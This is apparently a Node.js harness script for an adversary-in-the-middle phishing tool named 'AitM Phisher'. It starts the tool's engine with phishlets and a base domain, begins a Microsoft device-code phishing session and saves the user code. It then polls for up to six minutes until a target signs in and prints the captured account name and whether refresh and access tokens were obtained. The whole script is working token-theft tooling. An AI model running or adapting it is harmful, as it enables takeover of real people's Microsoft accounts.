'use strict';
// Live device-code probe for the operator: begins a Microsoft device code,
// writes it to .tmp/dc-live-code.txt, and polls until you sign in (up to 6 min),
// then reports the captured identity / indicators.
const fs = require('fs');
const path = require('path');
const { Engine } = require('../src/main/engine.js');
const APPDATA = process.env.APPDATA;

(async () => {
  const dataDir = path.join(__dirname, '..', '.tmp', 'dc-live-data');
  fs.rmSync(dataDir, { recursive: true, force: true });
  const engine = new Engine({
    root: path.resolve(__dirname, '..'), dataDir,
    certDir: path.join(APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: 'bobelocks.com', httpsPort: 9443, httpPort: 9080, openExternal: async () => {}
  });
  engine.on('log', (e) => { if (/devicecode|poll:|dc:/.test(e.type || '')) console.log('[log]', e.type, String(e.message || e.detail || '').slice(0, 140)); });
  await engine.start();
  const r = engine.dcBegin('microsoft', {});
  const sid = r.sessionId;
  for (let i = 0; i < 30; i++) {
    const d = engine.dcDescribe();
    const s = (d.sessions || []).find((x) => x.id === sid);
    if (s && s.userCode) { fs.writeFileSync(path.join(__dirname, '..', '.tmp', 'dc-live-code.txt'), `${s.userCode} ${s.verificationShort || s.verificationUri || ''}`); console.log(`CODE ${s.userCode} -> ${s.verificationShort || s.verificationUri}`); break; }
    await new Promise((res) => setTimeout(res, 500));
  }
  for (let i = 0; i < 360; i++) { // ~6 min
    await new Promise((res) => setTimeout(res, 1000));
    const d = engine.dcDescribe();
    const s = (d.sessions || []).find((x) => x.id === sid);
    if (!s) continue;
    if (s.status === 'captured' || s.status === 'authorized' || s.upn) {
      console.log('AUTHORIZED', JSON.stringify({ upn: s.upn, score: s.score, status: s.status, refresh: s.hasRefreshToken, mail: s.hasAccessToken }));
      try { console.log('detail', JSON.stringify(engine.dcDetail(sid)).slice(0, 400)); } catch (e) {}
      break;
    }
    if (i % 30 === 0) console.log(`[${i}s] status=${s.status}`);
  }
  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
